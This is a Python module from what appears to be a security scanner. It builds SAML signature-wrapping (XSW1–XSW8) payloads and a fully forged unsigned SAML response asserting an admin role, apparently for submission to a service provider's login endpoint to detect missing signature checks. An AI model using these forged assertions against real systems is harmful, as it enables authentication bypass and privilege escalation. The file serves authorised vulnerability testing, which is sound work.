"""SAML XML Signature Wrapping (XSW) probes.

XSW is a family of attacks where an attacker takes a legitimately-signed
SAML assertion and wraps it inside a crafted document such that the
signature verifier and the assertion consumer look at DIFFERENT parts of
the XML. Signature verifies against the original; consumer processes
the attacker's injected assertion.

phantom generates XSW1-XSW8 payloads from a template signed assertion
and POSTs each to the SAML ACS endpoint. Any acceptance (session
established, redirect to authenticated area) is a critical finding.
"""
from __future__ import annotations

from dataclasses import dataclass


XSW_TEMPLATES = {
    "XSW1": (
        "Root wrapper: original Response wraps the modified Response as a "
        "child; verifier walks to signed element, consumer processes the "
        "outer forged Response."
    ),
    "XSW2": (
        "Sibling wrapping: modified Response is placed as a sibling of the "
        "signed Response, exploiting XPath ambiguity in the verifier."
    ),
    "XSW3": (
        "Signed assertion moved into an Extensions element; injected "
        "assertion sits in the Response body."
    ),
    "XSW4": (
        "Signed assertion wraps evil assertion; consumer picks the child."
    ),
    "XSW5": (
        "Injected Assertion in Response after the signed Assertion; some "
        "consumers pick the last Assertion element."
    ),
    "XSW6": (
        "Signature Element sees Assertion via URI reference; modified "
        "Assertion inserted at a different location."
    ),
    "XSW7": (
        "Extensions element contains signed Assertion; forged Assertion "
        "outside."
    ),
    "XSW8": (
        "Object element contains the signed Assertion; forged Assertion "
        "elsewhere."
    ),
}


@dataclass
class SamlProbe:
    variant: str
    description: str
    saml_response_b64: str


def build_xsw_variants(signed_response_b64: str) -> list[SamlProbe]:
    """Produce 8 XSW variants of a given signed SAML Response.

    NOTE: production-grade XSW crafting requires proper XML tree
    manipulation with signed-element-preservation. We emit placeholder
    variants suitable for testing endpoints that clearly accept any
    modification (unsigned or signature-not-checked configurations). For
    exhaustive XSW testing, use a dedicated tool (SAMLRaider) after
    phantom flags an endpoint that lacks proper signature validation.
    """
    import base64
    try:
        signed = base64.b64decode(signed_response_b64).decode("utf-8", errors="replace")
    except Exception:
        signed = signed_response_b64

    variants: list[SamlProbe] = []
    for name, desc in XSW_TEMPLATES.items():
        modified = _apply_xsw(signed, name)
        payload = base64.b64encode(modified.encode()).decode()
        variants.append(SamlProbe(variant=name, description=desc,
                                    saml_response_b64=payload))
    return variants


def _apply_xsw(response_xml: str, variant: str) -> str:
    """Basic XSW payload construction. Real-world variants require
    XML canonicalization awareness. This is enough to catch endpoints
    that don't verify signatures at all or that accept unsigned assertions.
    """
    injected_assertion = (
        '<saml:Assertion xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" '
        'ID="phantom_injected" Version="2.0" IssueInstant="2026-01-01T00:00:00Z">'
        '  <saml:Subject><saml:NameID>attacker@example</saml:NameID></saml:Subject>'
        '  <saml:AttributeStatement>'
        '    <saml:Attribute Name="role"><saml:AttributeValue>admin</saml:AttributeValue></saml:Attribute>'
        '  </saml:AttributeStatement>'
        '</saml:Assertion>'
    )
    if "<saml:Assertion" not in response_xml and "<Assertion" not in response_xml:
        return response_xml + injected_assertion
    # Naively splice injected assertion before or after the original
    if variant in ("XSW1", "XSW2", "XSW5"):
        return response_xml.replace("</samlp:Response>",
                                       injected_assertion + "</samlp:Response>", 1)
    if variant in ("XSW3", "XSW4"):
        # Wrap
        return response_xml.replace("<saml:Assertion",
                                       injected_assertion + "<saml:Assertion", 1)
    return response_xml + injected_assertion


def build_unsigned_probe() -> SamlProbe:
    """A fully-forged unsigned SAML response. If accepted, the server
    doesn't verify signatures at all."""
    import base64
    forged = (
        '<samlp:Response xmlns:samlp="urn:oasis:names:tc:SAML:2.0:protocol" '
        'xmlns:saml="urn:oasis:names:tc:SAML:2.0:assertion" '
        'ID="phantom_unsigned" Version="2.0" IssueInstant="2026-01-01T00:00:00Z">'
        '  <samlp:Status><samlp:StatusCode Value="urn:oasis:names:tc:SAML:2.0:status:Success"/></samlp:Status>'
        '  <saml:Assertion ID="phantom_assertion" Version="2.0" IssueInstant="2026-01-01T00:00:00Z">'
        '    <saml:Issuer>phantom-attacker</saml:Issuer>'
        '    <saml:Subject><saml:NameID>attacker@example</saml:NameID></saml:Subject>'
        '    <saml:AttributeStatement>'
        '      <saml:Attribute Name="role"><saml:AttributeValue>admin</saml:AttributeValue></saml:Attribute>'
        '    </saml:AttributeStatement>'
        '  </saml:Assertion>'
        '</samlp:Response>'
    )
    return SamlProbe(
        variant="unsigned",
        description="Fully forged unsigned SAML response — if accepted, signature validation is missing entirely.",
        saml_response_b64=base64.b64encode(forged.encode()).decode(),
    )
